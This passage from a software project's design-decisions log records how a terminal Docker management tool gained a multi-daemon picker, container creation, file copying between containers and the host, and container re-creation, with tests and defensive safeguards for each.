`session.TestJobStartAndRemovalRace` (200 rounds, through `Session.Remove`) start a job and remove
its daemon at the same moment and assert that exactly one wins, every time.

### M5 — The picker reads the Docker context store (design D5)

**Decided:** `dockerctx.ListContexts` reads `contexts/meta/*/meta.json` under the configuration
directory and resolves each with the same `contextEndpoint` `--context` uses — the same TLS
material, the same rules. The implicit `default` context is listed as the CLI lists it (it is
`DOCKER_HOST` when that is set), and the current one is starred. Entries that cannot be used are
listed with the reason. A daemon is one member however it is named (`session.Canonical`): scheme,
host (case-insensitively), port, socket path (symbolic links resolved), and for TLS the CA and
client certificate by content and whether the server is verified.

### M6 — Notices are a fixed, small set (design D6)

**Decided:** from an unfocused member the status line carries a container exit (`die`, `oom`), the
member losing or regaining its connection, and — for a member added from the picker — its first
answer, or why it cannot be reached. Nothing else. Each names the member.

### M7 — A daemon added from the picker never asks on the terminal (design D7)

**Decided:** `session.Connect` opens the tunnel with `Interactive: false` and no `Stderr`: ssh runs
in batch mode from its first connection, without a controlling terminal (the tunnel's existing
`quiet`), and what it says is kept for the reason. A key that needs its passphrase, a password or
an unknown host key makes the member disconnected with ssh's words.

**Proof:** `session.TestPickedSSHNeverAsks` (an ssh stub that records batch mode, session
leadership and whether it could open `/dev/tty`), and the same against the real ssh client and a
real sshd with a passphrase-protected key and with an unknown host key
(`TestPickedSSHNeverAsksRealSSH`, `TestPickedSSHUnknownHostKeyRealSSH`).

### M8 — Read-only is one flag on every engine of the session (design D8)

**Decided:** the session carries the flag and hands it to every engine `Connect` builds, which
`engine.New` turns into both layers of D17 — the wrapper that refuses before a request is built,
and the request hook below the client. The picker says the session is read-only before anything is
added, and the strip marks every member `ro`. The test guard (B3) is per engine and unchanged.

### M9 — The launch is unchanged; the picker path never exits (design D9)

**Decided:** `main.go` keeps every check of the launch daemon, including the exit when it does
not answer. The explanations it prints come from the same functions the picker uses
(`session.ExplainTunnel`, `session.ExplainPing`, moved there from `main.go`); a failure on the
picker path is a disconnected member with that reason, never an exit.

### M10 — The keys: `M` for the picker, `>` and `<` for focus

**Decided:** `M` (members) opens the picker; `>` and `<` move focus to the next and previous
connected daemon, wrapping. None is used by any pane, kind action, view or the global switch —
`TestDaemonKeysDoNotConflict` presses each in every pane of every kind and checks that nothing but
the focus (or the picker) changed. In the picker: `Enter` focuses a member or adds a context, `d`
asks to remove a member and `y` confirms it (armed like every confirmation, B25), `r` reads the
store again, `Esc`/`q`/`M` close.

**Why these:** every lower-case letter and most capitals are already actions somewhere; `M` was
free everywhere, and `>`/`<` read as "next"/"previous" and are free in every pane, including the
Details pane, whose search bar only takes text while it is open. The design left both keys open
(its Open Questions).

### M11 — The strip has a line of its own, at every size

**Decided:** the second line of the screen, under the header: `Daemons`, then each member as
`◆N name ●` (the focused one bracketed and marked), and the keys at the right. The panes lose one
row to it at every size, with one member as with ten. When the members do not fit, the focused
one is always shown, the hidden ones are counted on either side (`‹2 more`, `3 more›`), and the
key reminder gives way first.

**Alternatives:** the header line (too full already at 80 columns: R11 keeps its endpoint whole),
or a strip shown only with two members or more (the spec asks for it in every layout, and a layout
that changes when a daemon is added is worse than one row less). **Cost:** one row fewer for the
panes everywhere. At 80×24 it comes out of the List, which shows three rows instead of four; the
Details pane keeps its seven. Three tests whose line sat on the last row now use a terminal one
row taller: a Space test, and the e2e search and repository tours.

### M12 — Answers carry the focus generation they were asked under

**Decided:** `Update` tags every command's answer — lists, details, plans, pickers, facts —
with a counter that a focus change increments, and drops an answer that carries an older value
before anything looks at it. The runtime's own messages (frame ticks, quit, the shell's terminal
hand-off) pass untagged. One mechanism, at one place, instead of a check in each handler that
would have to know which daemon its request went to.

**Proof:** `TestFocusChangeShowsOnlyTheNewDaemon` stalls the first daemon's container list so
that its answer arrives after focus has moved, and watches every frame for its objects.

### M13 — A job refused on a closing daemon is a failed job, not a missing one

**Decided:** when `StartOn` refuses (M4), the job is still recorded — failed, with "the daemon is
being removed from the session" — and its function never runs. Every view that starts a job keeps
its ID and later reads its outcome; a job that simply did not exist would have needed a new path
in each of them. In the desk a removal is decided on the same goroutine that starts jobs, so the
case cannot arise there; the lock is what makes it true for any other caller.

### M14 — What a member is called

**Decided:** its context's name; for an endpoint named directly (the `default` context), a short
form of it — `local` for the default socket, the socket path for another socket on this machine,
`[user@]host` for ssh, `host:port` for tcp. The strip shortens a name in its middle past 22
cells. The endpoint itself is always shown whole where a decision is made: the header, the picker
and every confirmation (R11).

### M15 — A picked daemon that does not answer is retried by the session

**Decided:** until a picked member has answered once it has no engine and no hub; the session
tries it again every 1 to 15 seconds (doubling), with the same `Connect`, and stops when it is
removed or the desk quits. Once it has answered, its hub's own reconnection takes over, as for the
launch daemon. A member that answers while nothing is focused — the session was empty — takes the
focus, and the status line says so. Focus moves only to connected members: `>`/`<` pass over the
others, and the picker's `Enter` on one says why it cannot be focused.

### M16 — Background exits are collected, at most one notice per member every 2 seconds

**Decided:** exits that arrive within two seconds of a member's last notice are held and said in
the next one (`… exited (code 1), and 2 more container event(s)`), and the notices of one frame
share the status line. The design asked for rate limiting without a figure; two seconds keeps a
crash loop on a busy daemon from owning the line while still saying the first exit at once.

### M17 — `DOCKER_DESK_SSH` is checked at launch even when the launch daemon is not ssh

**Decided:** an unusable `DOCKER_DESK_SSH` stops the program at launch (exit 2, as before for an
`ssh://` launch), whatever the launch daemon is. **Why:** the picker may later reach an `ssh://`
daemon with it, and must not quietly fall back to plain `ssh`. **Cost:** a malformed value that
used to be ignored when nothing was reached over ssh now refuses to start.

### M18 — The Jobs pane names a job's daemon only where it could be mistaken

**Decided:** `pull image redis:7 @staging` — the daemon's name is added to a job's line, and `on
staging` to its announcement, when the session has more than one member or the job is not the
focused daemon's. With one daemon the header already says it, and the screens of earlier rounds
are unchanged. A job's output (`Enter`) always says `on daemon <endpoint>`.

### M19 — "The operator guide" is the README and the in-app help

**Decided:** task 7.1 names the README and "the operator guide"; there is no separate guide in the
repository. The README's new section *Several daemons in one session*, its key table and the
picker's keys, and the `?` help's new *Daemons* section are that guide.
`TestDocumentedDaemonKeysAreTheKeySwitchs` reads the README and the help and checks every documented
key against the key switch, and that each does what both say.

### M20 — The picker lists what `docker context ls` lists, and a broken entry too

**Decided:** the same names, endpoints, descriptions and current marker as `docker context ls` —
`TestListContextsMatchesDockerCLI` runs the real CLI (29.9.3 here) on the same configuration
directory under three environments (none, `DOCKER_HOST`, `DOCKER_CONTEXT`) and compares entry by
entry; it is skipped where the CLI is not installed. One difference on purpose: the CLI refuses to
list anything when one context's metadata is malformed; the picker lists that entry as unusable,
with the parse error, and the rest as usual.

### M21 — No cap on the number of members

**Decided:** none, as the design deferred. Measured in the tests: each `ssh://` member holds one
ssh process and its streams; an idle background member holds one event stream and nothing else
(`TestBackgroundMemberHoldsOnlyItsEventStream`). Removing members and quitting return the
goroutine count to what it was before the session and leave no ssh process
(`session.TestNoGoroutineOrSSHLeftBehind`; the e2e scenarios count ssh processes after a removal
and after quit). A cap is a follow-up if real sessions need one.

### M22 — Round sixteen: what was run, and one old flake made deterministic

Nothing was committed (B12); the change is complete and not archived (B24). The commands and
their results are in the change's [`verification.md`](../openspec/changes/multi-daemon-session/verification.md).

`ui.TestSearchBarCostsNoRowWhenClosed` — B34's intermittent test, whose two screenshots differ by
a live CPU figure — failed more often under `-race` on this tree than on `HEAD` (16 of 20 runs
against 8 of 20, measured back to back in a clean worktree of `HEAD`): every frame now also draws
the strip, which widens the window in which a statistics sample can land between the two
screenshots. The test now holds the fake's statistics still before it takes them, and passed 20 of
20 under `-race`. Nothing else about it changed.

## Round seventeen — creating a container

The request: create a container from the Containers kind — image, name, ports, environment,
mounts, restart policy and command — as one form that is its own confirmation, and one job that
pulls the image when it is missing, creates the container and starts it. The plan is the OpenSpec
change [`create-container`](../openspec/changes/create-container/) (proposal, design D23–D30,
spec deltas for `container-creation`, `mutation-safety` and `background-jobs`, tasks). It was
implemented in one pass with the instruction to decide and record rather than ask; the design's
decisions are D23–D30 below, and every choice the plan left open is an entry after them, from C1.

### D23 — The create plan is a chain of three steps with declared dependencies

**Decided:** a create plan is `pull (only when needed) → create → start`. `plan.Step` gained
`DependsOn []int` (indices of earlier steps that must have succeeded), `ProducesID bool` (the
create returns the daemon's ID) and `IDFrom int` (a later step sends that ID instead of its own;
`-1` means none). `Execute` keeps an outcome per step; a step whose prerequisite did not succeed —
failed, or was itself skipped — is not attempted, is logged as `↷ skipped <step> — <prerequisite>
did not succeed`, advances the progress counter, and is counted apart: a chained plan's output
ends with `N succeeded, M failed, K skipped`, and a job with any failure still ends failed. Plans
without dependencies — prunes, projects, selections, pins — keep "one failure does not stop the
rest" (their tests are unchanged and pass).

*Alternatives:* one engine call that pulls, creates and starts (hides three requests, loses the
pull's progress and the created-but-not-started state); a builder closure that keeps the ID to
itself (not a pure, inspectable plan). Rejected.

*Cost:* `Step` grows by four fields, `Execute` by a dependency check and an ID hand-off, the
summary by a skipped count. The rule is stated in the `background-jobs` spec, not only in code.

### D24 — The spec is a plan-level value; the engine takes its own options type

**Decided:** `plan.ContainerCreateSpec` (image, name, ports, env, mounts, restart, command) is what
the form parses to and what `Step.Create` carries. The engine has its own
`engine.ContainerCreateOptions`, mapped in `moby.go` to `container.Config` and
`container.HostConfig`: `ExposedPorts`/`PortBindings`, `Mounts` with an explicit `volume`/`bind`
type, `RestartPolicy`, `Env`, `Cmd`, `Image`, `Name`. Nothing else in `HostConfig` is set — no
privilege, no auto-remove, no publish-all, no `Binds`. `plan.CreateOptions` is the one mapping
between the two.

*Alternative:* `container.HostConfig` in the plan. Rejected: the client library's types would
reach the pure planning layer and the UI (D6).

*Cost:* two near-identical types and one mapping function, with a test.

### D25 — Validation and parsing are plan functions, used by the form

**Decided:** `internal/plan` holds `ParsePort`, `ParseEnv`, `ParseMount`, `ParseRestart`,
`SplitCommand` (moved from the UI, where the shell form used it) and `ContainerCreate(snap, spec)`.
Input problems come back as a `*plan.FieldError` naming the field and the entry, never as
`Plan.Blockers`: a form's plan with blockers would be dropped silently. The builder checks what
needs the daemon's state, against the fresh snapshot: a name already in use, a host port repeated
on the same address and protocol (`0.0.0.0` and "every address" are the same). Anything else is
the daemon's to refuse, and its message is the job's.

*Alternative:* validate in the UI. Rejected: the rules would be untested outside a terminal, and
the builder must check them again anyway.

*Cost:* the parsers' syntax is the desk's, a subset of `docker run`'s (C3).

### D26 — One form model, and the create form is a list of fields

**Decided:** `dlgForm` holds `fields []formField` (text, list or choice) and a focused field. Pull,
volume, network and shell are one text field each; create has seven. Keys are taken before the
text input sees them: `Tab`/`Shift+Tab` between fields, wrapping; `↑`/`↓` between rows;
`←`/`→` cycle the restart policy; `Ctrl+N` appends an entry; `Ctrl+X` removes the focused one
(clears it when it is the last); `Enter` submits; `Esc` closes. `Ctrl+D` is not used: the text
input binds it to delete-forward. The restart policy is a choice row; `on-failure` shows a second
row for the retry limit (empty means none).

*Alternative:* a separate `dlgCreate`. Rejected: two key handlers, two renderers.

*Cost:* the four existing forms moved onto the field model; their behaviour, screens and tests
are unchanged (C5 is the one exception).

### D27 — The form body scrolls; the summary is part of it

**Decided:** `formBody` takes `maxBody` like the plan and picker bodies. The create form pins the
daemon at the top and, at the bottom, the focused field's syntax hint, any error, `field i of n`
and the keys (packed onto as many lines as the width needs, never cut). Between them the fields and
the summary scroll as one window that always contains the focused field (or, for a list longer
than the window, its focused entry). The summary restates every value as it will be sent — the
normalized image and whether the last image list has it ("present on this daemon" / "it will be
pulled first"), the name or that the daemon assigns one, each port `host → container/proto`,
each environment entry, each mount `source → destination (type, ro)`, the restart policy and the
command — and a value that does not parse is shown there, marked, as it is typed.

*Cost:* the summary may be a refresh behind; on Enter the plan is built from a fresh snapshot,
which decides the pull.

### D28 — The engine method, the read-only tripwire and the fake daemon

**Decided:** `Engine.CreateContainer(ctx, ContainerCreateOptions) (string, error)`, overridden in
`readonly.go`; `TestReadOnlyCoversEveryMutation` now counts 19 and `TestReadOnlySendsNothing`
calls it through both layers. The fake daemon serves `POST /containers/create`: it decodes the
request (`Config`, `HostConfig.PortBindings`, `Mounts`, `Binds`, `RestartPolicy`), answers 404
`No such image: <ref>` for an absent image, 409 for a name in use, 400 for an invalid name, a
relative mount target or a retry limit on a policy that takes none — checked before any volume is
created — and otherwise records a `created` container, creates a named volume the way the daemon
does, emits `container`/`create` and answers 201 `{"Id", "Warnings"}`. The existing start
handler runs it. `scripts/cli-crosscheck.sh` drives the endpoint with the real `docker create`
(19 checks, including the CLI's own pull after the 404).

*Cost:* the fake records the decoded create requests (`CreateRequests`) so engine and UI tests can
assert the body.

### D29 — Only the form and the job see the environment values

**Decided:** the heading is the design's; what it means is that the job's *record* carries the
container and its image, never an environment value — the values travel only in the form and in
the request. The create step is described as `create container <name> from <image>` (and its short
ID once it has one); the job is titled `create container` and labelled by the name, or by the
image when the daemon names it. The plan's effects give the number of environment variables, not
them. A malformed entry is quoted in its error by its first twelve characters only. A UI test
creates with `TOKEN=s3cret` and asserts the job's title, target, status, error, output and the
status line never contain it, while the form showed it.

### D30 — After a successful start, nothing special is needed

**Decided:** the daemon's `container` create and start events mark the list dirty through the live
hub; the debounced refresh shows the new row. No post-job refresh was added. The UI test and the
end-to-end test wait for the row to appear running.

### C1 — `IDFrom` is honoured only for an earlier step that declares `ProducesID`

Design D23 says `IDFrom: -1` means none. Every existing step literal leaves the field at its zero
value, 0, which would read as "take step 0's ID". Rather than touching every literal, `Execute`
uses `IDFrom` only when it names an earlier step with `ProducesID` set; no existing plan sets
that, so 0 means nothing for them. The create builder still sets `-1` explicitly. A `DependsOn`
index that is not earlier than the step blocks it (it is skipped) rather than being ignored.

### C2 — `SplitCommand` understands the backslash, and an empty command is the caller's call

The splitter moved to `plan` and gained backslash escapes — outside quotes `\x` is `x` (so
`a\ b` is one argument); inside double quotes only `\"` and `\\`; inside single quotes nothing —
because the task asked for escapes to be tested and a create command is likelier to need one. A
lone trailing backslash is refused. Empty input yields no arguments and no error: for create it
means the image's own command. The shell form keeps "enter the command to run, e.g. sh" through
its own wrapper, `splitShellCommand`.

### C3 — The parsers' syntax, where `docker run` allows more

- A port with no host port (`80`, `0.0.0.0::80`, `[::1]::80`) publishes on a port the daemon
  picks, as `-p 80` does; `8080:` and `:80` are refused. Port ranges (`8000-8010:80`) and `sctp`
  are not offered.
- An unbracketed IPv6 host address is refused with the bracket hint rather than mis-split.
- A bare `NAME` environment entry (Docker's "take it from my environment") is refused: the desk
  never passes its own environment to a container.
- A mount's mode is `ro` or `rw`; Docker's other options (`z`, `Z`, propagation) are not offered.
  A volume source must be a valid volume name (two or more characters); anything starting with `/`
  is a host path.
- A container name follows the daemon's rule (two or more of letters, digits, `_ . -`, starting
  with a letter or digit); the fake daemon applies the same rule.
- Blank entries in a list field are ignored, so an entry added and left empty sends nothing.

### C4 — The form's raw text is parsed by a pure function, `plan.ParseCreate`

Task 4.4 says the form parses its values into a spec. That parsing is `plan.ParseCreate(CreateInput)`,
so the rule "which field and which entry is wrong" is tested in `plan` and the UI only moves the
focus to `FieldError.Field`/`Entry`. A refusal from the fresh-snapshot check (a name taken
meanwhile) comes back through the same `FieldError` and lands the focus the same way.

### C5 — Every form now ignores an Enter typed ahead of it

Before this change only the shell form (pre-filled) ignored Enter until armed. The
`mutation-safety` delta says a creation is sent only on Enter on a form that has been on screen
long enough to read; pull, volume and network are creations too, so the arming rule now applies to
every form. With the default arming delay it is invisible to an operator who reads the form; the
UI tests run unarmed, as before, and `TestCreateEnterTypedAheadSendsNothing` runs armed.

### C6 — The created-but-not-started case says so, and so does a cancel

When a create succeeded and its start did not run or did not succeed — refused, skipped, or the
job cancelled between them — the job's output adds `<name> was created but not started: it exists
in the created state`. A cancel in a chained plan also lists each step already done. For a
container the daemon named, the name in the output is read back with one inspect after the create
(a read; it is not shown before the create, since it does not exist).

### C7 — The chosen restart policy is drawn in brackets

Colour alone would not show which of the four policies is chosen on a monochrome terminal (the
desk supports `NO_COLOR`); the chosen one is `[on-failure]`.

## Round eighteen — copying files between a container and this machine

The request: from the Files view on a container, copy the highlighted path out to this machine
and a local path in to it — the round the Files view deliberately left out (V14, V22), extended
to writing. The plan is the OpenSpec change
[`container-file-copy`](../openspec/changes/container-file-copy/) (proposal, design W1–W10, spec
deltas for `container-file-copy`, `files-explorer` and `mutation-safety`, tasks). Its tasks call
it round seventeen; creating a container had already taken that number, so it is round eighteen
here (W11). It was implemented in one pass with the instruction to decide and record rather than
ask; W1–W10 are the design, and every choice the plan left open, or the code contradicted, is an
entry after them, from W11.

**Left out**, as the proposal says: copying between two containers or two daemons; a local file
browser (the local side is a typed path, `~` expanded, as in the export dialog); copying an
image's files, or any change to the image's tree view; sizes for paths a container added,
previews, hashes, or a difference beyond the daemon's change list (V22 stays true for the tree);
ownership, extended attributes, ACLs and sparse files; a command-line flag, globs or filters; and
any way to replace an existing local path.

### W1 — Two keys in the Files view, two forms in the existing field model

**Decided:** `onFilesKey` answers `o` (out) and `i` (in) on a container only; on an image both set
one status sentence and open nothing. In read-only mode `i` is refused there, before any form;
`o` is not, since it only reads the daemon. Copy out is one text field, *Local destination*,
empty, with `~/<base of the path>` as its placeholder; copy in is two, *Local source* (empty) and
*Container destination* (the highlighted path). Each form's body names the container (and the
daemon), the rule of W3 in one sentence, and the effects. Copy in's Enter walks the source in a
`tea.Cmd` with `formBusy`, so a large tree does not freeze the desk; its answer opens the plan
dialog.

*Alternative:* the create form's seven-field shape, with the container path as an editable field
on copy out. Rejected: the cursor already names it, and an editable source invites copying
something other than what is highlighted.

*Cost:* two more form kinds, drawn by their own body function (`copyBody`), and a `cp` payload on
the dialog.

### W2 — `internal/transfer` owns the host-side rules

**Decided:** a new package with no UI and no engine: `Scan` (count without opening), `Tar` (write
a local path as a tar whose single top-level entry is a given name) and `Extract` (write a tar's
single top-level entry at a path that must not exist). Every rule is enforced and tested there:
names cleaned and refused when empty, absolute, holding a `..` component or a NUL; directories and
files first, symlinks and hard links last, and any entry beneath one of the archive's own
symlinks refused; symlinks recreated and never followed; hard links recreated only to a file the
same extraction wrote (and sent as regular files when archiving); devices, FIFOs and sockets
never opened or recreated, counted in `Skipped` with their escaped names; the destination made by
`O_CREAT|O_EXCL` or `Mkdir`, so "it exists" is decided atomically; everything created removed on
an error or a cancelled context; permission bits applied with `Chmod`.

*Alternative:* put it in `internal/files`. Rejected: that package is the index and its merge, and
keeps the "no contents" rule visible by never touching the host filesystem.

*Cost:* one more package and its tests — table-driven hostile archives, a cancelled context and
an injected `ENOSPC`, each walking a temporary root before and after.

### W3 — The destination is the path named, in both directions

**Decided:** out, `GET /containers/{id}/archive?path=<source>` answers a tar whose top-level entry
is the source's base name and an `X-Docker-Container-Path-Stat` header; the desk checks the stat's
name is the base it asked for and extracts the top-level entry *as* the local destination. In,
`PUT /containers/{id}/archive?path=<parent(destination)>` with entries rooted at
`base(destination)`, `noOverwriteDirNonDir=true` and no `copyUIDGID`: the daemon extracts relative
to the parent, so exactly the named path is created, or its same-named files replaced. The parent
must exist on both sides.

This differs from `docker cp`, which nests a source inside a destination directory that exists.
The gain: a confirmation that states exactly what will be written, and a local "refuse what
exists" rule that means something.

*Alternative:* send the source's base and let the daemon apply `cp`'s nesting. Rejected: the
confirmation could no longer name the resulting path.

*Cost:* an operator used to `docker cp` must name the full path; both forms say so, and the
README states it as a deliberate difference.

### W4 — Two engine methods, one of them a mutation

**Decided:** `CopyFromContainer(ctx, id, path) (Archive, error)` — a GET, listed in the read-only
test's `readMethods` — and `CopyToContainer(ctx, id, dest, content) error`, a mutation, overridden
in `readonly.go` (and refused by the request hook beneath it). `Archive` carries the stream and an
engine-owned `PathStat` (name, size, mode, link target), never the client library's type. The
read-only coverage test counts 20 mutating methods, up from 19: the tripwire did its job.

*Alternative:* one method with a direction flag. Rejected: it would make a read and a mutation
indistinguishable to the read-only wrapper and its test.

*Cost:* none beyond the two methods.

### W5 — Copy out is a job, not a plan

**Decided:** copy out changes no daemon object, so it has no `plan.Plan` and no `y` step: its form
names the container path and the absolute local path and refuses what exists, and Enter starts
one job — `CopyFromContainer`, then `transfer.Extract`. Progress is bytes against the stat's size
for a file, and entries for a directory. `c` in the Jobs pane cancels it; the cancellation reaches
the extractor, which removes what it wrote, and the job says so.

*Alternative:* a plain goroutine like export's write. Rejected: a directory can be hundreds of
megabytes, and long work in the desk is a job with progress and a cancel.

*Cost:* one job body in the UI package (`startCopyOut`).

### W6 — Copy in is a plan with one streamed step

**Decided:** `plan.CopyIn(ctx, container, spec)` walks the source first; a missing or unreadable
source, the root `/`, a source that is itself a special file, and a destination that is not an
absolute path other than `/` are returned as errors, so the form stays open with the reason. The
plan has one `OpCopyIn` step whose `Step.Copy` carries the source, the destination and the walk;
`TierConfirm`, so only `y` proceeds. `Execute` writes the tar into an `io.Pipe` on one goroutine
while `CopyToContainer` reads the other end; the first error wins, a local one over the upload
error it caused, and the job reports what it actually sent.

*Alternative:* start the job from the form and let the form be the confirmation. Rejected:
copying in can replace files, and confirmations of mutations are the plan dialog's.

*Cost:* a `confirm` flag on `planMsg` (a form's plan normally runs on Enter) and a goroutine per
copy.

### W7 — The local path, and the view after a copy in

**Decided:** local paths go through `report.ExpandPath`, as the export dialog's do, and are checked
with `os.Lstat` on Enter; the form shows the absolute path as it is typed. After `y`, the view
records the copy-in job (`filesState.copyWatch`); the frame tick sees it end, forgets it, and
calls `readChanges()` once for that container. The image's tree and index are untouched, so an
added file appears with no size and a changed one keeps the image's. Closing the view, or moving
it to another object, ends the watch. Copy out starts no view work.

*Alternative:* read the change list when the job starts. Rejected: the daemon would usually not
have written anything yet.

*Cost:* one field and one check per frame.

### W8 — The fake daemon has a container filesystem and both archive endpoints

**Decided:** `fakeengine.Container` gains a small in-memory tree, made on first use with the
directories every root has; `SeedFiles` adds paths, and the demo seeds `shop-web-1` with nginx's
configuration, its front page, a symlinked `current.conf`, `/bin/sh` as a link, a FIFO, and the
files its change list names (W17). `GET` resolves symlinks in every component but the last, as
the daemon does, answers 404 with the daemon's words, and streams the tar in 32 KiB pieces with
`ArchiveChunkDelay` between them, so a copy can be watched and cancelled. `PUT` requires an
existing directory, checks the whole upload with `transfer.CheckName` (so the fake cannot be more
permissive than the desk) and the no-overwrite rule before changing anything, replaces
same-named entries, and records each upload (`Uploads()`). `HEAD` answers the stat alone, which
`docker cp` asks for before an upload. `make crosscheck` gained a `cp` section: a file and a
directory each way, symlinks, a missing path, a missing parent and a file over a directory.

*Alternative:* a real temporary directory per container. Rejected: the fake's state is in memory,
deterministic and shared across goroutines.

*Cost:* `archive.go` in the fake, and the fake now imports `transfer` for its name rule.

### W9 — Skipped is not an error; escaping is

**Decided:** a special file is not an error: the job lists `skipped <name>: not a regular file,
directory or symlink` and the copy succeeds. An absolute name, a `..` component, a NUL, a second
top-level entry, an entry beneath the archive's own symlink or a hard link out of the destination
stops the copy, removes what was written, and names the entry. Data that cannot be represented is
different from an archive trying to escape.

*Cost:* none.

### W10 — Modes are copied; ownership is not

**Decided:** out, the extractor applies the archive's permission bits and never chowns: the files
belong to whoever runs the desk. In, the tar's headers carry the local permission bits, the
modification time and uid/gid 0 with no user names; the daemon's extraction policy decides
ownership, as with `docker cp` without `-a`. Extended attributes, ACLs and sparse files are not
represented. The forms say contents and modes, not ownership.

The design said timestamps are restored on neither side. That holds out; in, the daemon applies
the header's time, as it does for `docker cp`, and zeroing it would date every copied file 1970.
The README says so.

*Cost:* a copied-out file is dated by the copy, not by the container.

### W11 — Round eighteen, not seventeen

The tasks name this round seventeen. Round seventeen is creating a container, already recorded,
so this is eighteen; the decisions keep the design's numbers, W1–W10.

### W12 — The daemon does emit an event for a copy

The design says Docker emits no event for a file copy. It does: a container `archive-path` event
for a GET and `extract-to-dir` for a PUT (`events.ActionArchivePath`, `ActionExtractToDir` in the
API types). Nothing changes in W7: the live hub marks the container list dirty on any container
event, which never re-reads the Files view's change list, so the job watch is still what makes
the view follow a copy. The fake now emits both events, as a daemon would.

### W13 — A directory's mode is applied after its contents, deepest first

The design says modes are applied "for directories before their children". A directory whose mode
has no write bit — `0555` is common — would then refuse its own entries for anyone but root. The
extractor makes directories `0700`, writes everything, and applies each directory's mode last,
deepest first; a directory listed twice takes the mode given last. Clean-up opens a narrowed
directory again before emptying it.

### W14 — Only the permission bits; set-id and sticky bits are not applied

Copying out applies `mode & 0777`. A set-uid binary copied out of a container would otherwise be
set-uid to the operator on this machine — not an escalation, but not what anyone asked for. `Tar`
likewise sends `fi.Mode().Perm()`.

### W15 — `Tree` has `Links` and `Removed`, and `Bytes` is an `int64`

The design's `Tree` is `{Entries, Files, Dirs, Bytes int, Skipped}`. Symlinks are counted apart
(`Links`), because "12 files" should not include links; `Removed` is how many paths a failed
extraction removed, which the job reports; `Bytes` is an `int64`, as every size in the desk is.

### W16 — Escaping moved to a leaf package, `internal/escape`

`transfer` names skipped entries with `files.Escape`, and the fake imports `transfer` for its name
rule — which made `fakeengine → transfer → files → forensics → engine` a cycle in the engine's
tests. The function moved, unchanged, to `escape.Name`, and `files.Escape` calls it: one mapping,
no cycle.

### W17 — The demo's `state.db` is where its change list says

The design seeds `/var/lib/app/state.db`; the demo's change list (V21) adds
`/var/lib/nginx/state.db`. The container filesystem follows the change list, so the file the view
marks as added is the one `o` copies.

### W18 — The fake's upload adds to the change list

A copy-in that the change list did not show would make W7's re-read prove nothing. The fake's
`PUT` appends what `docker diff` would then print: the path added (or changed, if it was there),
and each directory above it changed, unless already listed.

### W19 — What `o` refuses in the view, and what read-only shows

`o` on the root, or on a path the container deleted (struck through, or beneath a deleted
directory), says there is nothing to copy and opens nothing. In read-only mode the footer offers
`o` and not `i`, as the Space view drops its keys; the help lists `i` as refused there.

### W20 — The change list is read again however a copy in ends

The design reads it again after a successful copy. A copy that failed or was cancelled may have
written part of the archive before it stopped (the daemon extracts as it reads), so the list is
read again whatever the end, and the status line says which: *Copied into …; its change list was
read again*, or that the copy did not complete and part of it may have been written.

### W21 — The walk is not "preparing", and Escape stops it

`m.preparing` puts *reading the daemon's current state* in the status line, which a local walk is
not. Copy in's walk takes the plan sequence number (so a late answer to a closed form is dropped)
and a context of its own, which closing the form cancels.

### W22 — Copy out's Enter is not delayed by the arming rule

The create and shell forms ignore an Enter typed within the arming delay (C5, B35). Copy out's
local path starts empty and must be typed, as pull's name is, and an empty one is refused; it
writes only a path that did not exist. Copy in's Enter only walks the source; consent is the
plan dialog's `y`, which is armed.

## Round nineteen — re-creating a container on the build its tag names now

The request: when Containers › Changes finds that a container's tag names a newer build of the
same platform, let the operator re-create the container on it from the tab, instead of leaving
the desk to rebuild a `docker run` from `docker inspect` by hand. The plan is the OpenSpec change
[`recreate-container`](../openspec/changes/recreate-container/) (proposal, design 1–14, spec
deltas for `container-recreation`, `image-changes` and `mutation-safety`, tasks). It was
implemented in one pass with the instruction to decide and record rather than ask; G1–G14 are
the design's decisions, and every choice the plan left open, or the code or a real daemon
contradicted, is an entry after them, from G15.

**Left out**, as the proposal says: cloning a setting outside the reproducible set (the refusal is
the answer); a pull, a retag, an automatic rollback, or removing the old container; a second entry
point (no list key, no menu entry, no CLI flag); reading, interpolating or running a compose file;
copying a container to another daemon; re-creating from an image ID or a digest reference; and
editing the configuration in the dialog. No re-create has been sent to a real daemon (G13).

### G1 — The entry point is `A` on Containers › Changes only

The verdict, both image identities and the cached facts live on that tab, so the action is next
to the finding. `A` is handled by `onChangesKey`, like the tab's `Enter`, so it works with the
Details pane focused. It is not in `kindActions`: it has no `setOp` and cannot run on a
selection, and it refuses with a status sentence while Containers has one. Read-only mode
refuses it at the key, before any request. *Alternatives:* a list key that reads the pair first
(a second path to maintain); a menu entry that only opens the tab (noise).

### G2 — Stop, rename, create, start; the old container is kept

The plan is exactly those four steps — the stop only when the container is active — each
depending on the one before (D23's chain). The old container is renamed
`<name>-previous-<first 12 hex of its ID>`, the base shortened to keep the whole within 128
characters, then `-2` … `-9` while the snapshot has that name; past that the plan is blocked. The
name is validated with the form's own `validName`. *Why keep it:* removing it destroys its
writable layer and the only way back; a rename is reversible. *Alternatives:* remove before
create (unrecoverable on a create failure); create under another name and swap (two renames, and
a window with no container under the name). Compose tools may list the old container under the
same service, because its labels are carried: the dialog says so.

### G3 — The clone is a closed model derived from the inspect document

`plan.Clone` decodes the container's raw inspect into a narrow struct of the fields it carries
and the families it refuses; every field is one or the other (G18 is the field-by-field review).
An unmodelled field would otherwise be dropped silently — the mistake the feature exists to
prevent. *Alternatives:* post the inspect back as the create body (runtime fields the create API
rejects, and the engine's narrow types bypassed); model every Docker field (the desk becomes
`docker run`). **Limitation:** the review covers the pinned API (moby `api` v1.56.1). A field a
newer daemon adds is not detected and would not be carried. TESTING says so too.

### G4 — Environment values are read in the plan and rendered nowhere

The engine's typed detail keeps its `EnvCount` contract (D29); `Clone` reads the values from
`Raw`, because the daemon needs them, and `CloneSpec.Env` holds them. Everything that renders the
spec uses `EnvNames`. The dialog, effects, warnings, job title, target, log, status line and
errors are tested with a sentinel value, in the plan, the UI and end to end. A daemon's refusal
of the create is passed on with every carried value of four characters or more replaced by
`‹value hidden›`; shorter values are not hidden, because replacing every `1` or `on` would make the
daemon's message unreadable and a value that short is not a secret. `Clone`'s own errors never
quote the decoder's message, which can include bytes of the document.

### G5 — One new mutation and a wider create

`RenameContainer` joins `Engine`, is refused by `readonly.go` and counted (20 → 21).
`ContainerCreateOptions` gains the clone's fields, all of them zero for the form. Unlike the
design, `Info` gains three fields from the same `/info` answer — the daemon's default log
driver, default runtime and cgroup version (G16). No request was added.

### G6 — The derivation and the plan live in `internal/plan`

`recreate.go` holds `Clone`, `CloneRefusals`, `PreviousName`, `SetAsideName` and
`ContainerRecreate`. `plan` owns what a mutation will do. A package of its own would be a
